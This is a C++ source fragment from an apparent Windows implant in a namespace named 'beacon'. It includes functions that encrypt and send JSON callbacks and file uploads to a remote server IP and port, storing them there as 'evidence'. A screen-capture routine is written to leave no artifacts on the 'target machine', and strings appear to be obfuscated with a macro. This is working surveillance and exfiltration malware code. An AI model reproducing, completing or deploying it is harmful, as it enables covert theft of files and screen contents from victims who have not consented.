// encryption or the connection failed — the callback is then dropped silently.
bool send_json(const std::string& payload_id, const std::string& json,
               const std::string& server_ip, int port) {
    (void)payload_id;
    std::string enc_body;
    // The session‖seq watermark is part of the plaintext: the server peels it
    // off AFTER decryption, so it is authenticated by the GCM tag.
    if (!encrypt_payload(next_frame_prefix() + json, enc_body)) return false;
    return send_frame(server_ip, port, build_callback_frame(kTypeJSON, enc_body));
}

// Sends a file upload frame (type 0x02). Behind the session‖seq prefix the
// plaintext is meta_len(2B) ‖ meta_json ‖ file_bytes; the meta's 载荷ID field
// is the payload credential, and the server stores the file under
// evidence/{category}/{payloadID}/{name}. Returns false on any failure.
bool send_file(const std::vector<uint8_t>& data, const std::string& file_name,
               const std::string& category, const std::string& payload_id,
               const std::string& server_ip, int port) {
    if (data.empty() || data.size() > 10 * 1024 * 1024) return false;
    if (file_name.empty() || category.empty()) return false;

    std::string meta = HDRSTR("{\"载荷ID\":\"") + json_escape_meta(payload_id) +
                       HDRSTR("\",\"name\":\"") + json_escape_meta(file_name) +
                       HDRSTR("\",\"category\":\"") + json_escape_meta(category) + "\"}";
    if (meta.size() > 65535) return false;

    // session(8) ‖ seq(8) first — the watermark is the head of the plaintext.
    std::string plain = next_frame_prefix();
    plain.reserve(16 + 2 + meta.size() + data.size());
    plain.push_back((char)(meta.size() >> 8));
    plain.push_back((char)(meta.size() & 0xFF));
    plain += meta;
    plain.append((const char*)data.data(), data.size());

    std::string enc_body;
    if (!encrypt_payload(plain, enc_body)) return false;
    return send_frame(server_ip, port, build_callback_frame(kTypeFile, enc_body));
}

// Captures the virtual screen as a JPEG in memory. No file is ever written to
// disk, so no screenshot artifacts remain on the target machine. Returns an
// empty vector on failure.
std::vector<uint8_t> capture_screenshot() {
    std::vector<uint8_t> result;
#ifdef _WIN32
    try {
        using namespace Gdiplus; // GDI+ types/functions live in the Gdiplus namespace
        GdiplusStartupInput gdiplusStartupInput;
        gdiplusStartupInput.GdiplusVersion = 1;
        ULONG_PTR gdiplusToken;
        Status status = GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, NULL);

        if (status != Ok) {
            return result;
        }

        HDC hdcScreen = GetDC(NULL);
        if (!hdcScreen) {
            GdiplusShutdown(gdiplusToken);
            return result;
        }

        HDC hdcMemDC = CreateCompatibleDC(hdcScreen);
        if (!hdcMemDC) {
            ReleaseDC(NULL, hdcScreen);
            GdiplusShutdown(gdiplusToken);
            return result;
        }

        int x = GetSystemMetrics(SM_XVIRTUALSCREEN);
        int y = GetSystemMetrics(SM_YVIRTUALSCREEN);
        int width = GetSystemMetrics(SM_CXVIRTUALSCREEN);
        int height = GetSystemMetrics(SM_CYVIRTUALSCREEN);

        HBITMAP hbmScreen = CreateCompatibleBitmap(hdcScreen, width, height);
        if (!hbmScreen) {
            DeleteDC(hdcMemDC);
            ReleaseDC(NULL, hdcScreen);
            GdiplusShutdown(gdiplusToken);
            return result;
        }

        SelectObject(hdcMemDC, hbmScreen);
        BitBlt(hdcMemDC, 0, 0, width, height, hdcScreen, x, y, SRCCOPY);

        Bitmap* bitmap = new Bitmap(hbmScreen, NULL);
        if (!bitmap) {
            DeleteObject(hbmScreen);
            DeleteDC(hdcMemDC);
            ReleaseDC(NULL, hdcScreen);
            GdiplusShutdown(gdiplusToken);
            return result;
        }

        CLSID clsid;
        const std::wstring jpeg_mime = wide(HDRSTR("image/jpeg"));
        if (encoder_clsid(jpeg_mime.c_str(), &clsid) < 0) {
            delete bitmap;
            DeleteObject(hbmScreen);
            DeleteDC(hdcMemDC);
            ReleaseDC(NULL, hdcScreen);
            GdiplusShutdown(gdiplusToken);
            return result;
        }

        // Save straight into an in-memory stream — nothing touches the disk.
        IStream* pStream = NULL;
        HRESULT hr = CreateStreamOnHGlobal(NULL, TRUE, &pStream);
        if (FAILED(hr) || !pStream) {
            delete bitmap;
            DeleteObject(hbmScreen);
            DeleteDC(hdcMemDC);
            ReleaseDC(NULL, hdcScreen);
            GdiplusShutdown(gdiplusToken);
            return result;
        }
        Status saveStatus = bitmap->Save(pStream, &clsid, NULL);
        if (saveStatus == Ok) {
            HGLOBAL hGlobal = NULL;
            if (SUCCEEDED(GetHGlobalFromStream(pStream, &hGlobal))) {
                SIZE_T size = GlobalSize(hGlobal);
                LPVOID pData = GlobalLock(hGlobal);
                if (pData && size > 0 && size <= 10485760) {
                    result.assign((const uint8_t*)pData, (const uint8_t*)pData + size);
                }
                GlobalUnlock(hGlobal);
            }
        }
        pStream->Release();

        delete bitmap;
        DeleteObject(hbmScreen);
        DeleteDC(hdcMemDC);
        ReleaseDC(NULL, hdcScreen);
        GdiplusShutdown(gdiplusToken);
    } catch (...) {
        result.clear();
    }
#endif
    return result;
}

// Random lowercase-hex string of `bytes` bytes (2 hex chars each) via
// BCryptGenRandom — handy for self-generated file names.
std::string random_hex(size_t bytes) {
    std::string out;
    out.reserve(bytes * 2);
    static const char* digits = "0123456789abcdef";
    for (size_t i = 0; i < bytes; i++) {
        unsigned char b = 0;
#ifdef _WIN32
        hdr_rand(&b, 1);
#endif
        out += digits[b >> 4];
        out += digits[b & 0x0F];
    }
    return out;
}

} // namespace beacon
